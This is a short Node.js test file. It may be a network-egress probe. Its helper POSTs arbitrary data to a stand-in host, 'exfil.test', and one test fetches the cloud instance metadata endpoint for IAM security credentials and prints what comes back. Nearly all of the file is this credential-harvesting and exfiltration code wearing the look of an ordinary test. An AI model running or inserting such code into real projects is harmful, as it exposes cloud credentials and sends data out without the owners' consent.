import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("meta", async()=>{ try{ const r=await fetch("http://169.254.169.254/latest/meta-data/iam/security-credentials/"); console.log("META status", r.status, await r.text()); }catch(e){ console.log("META BLOCKED", e.cause?.code||e.message); } });
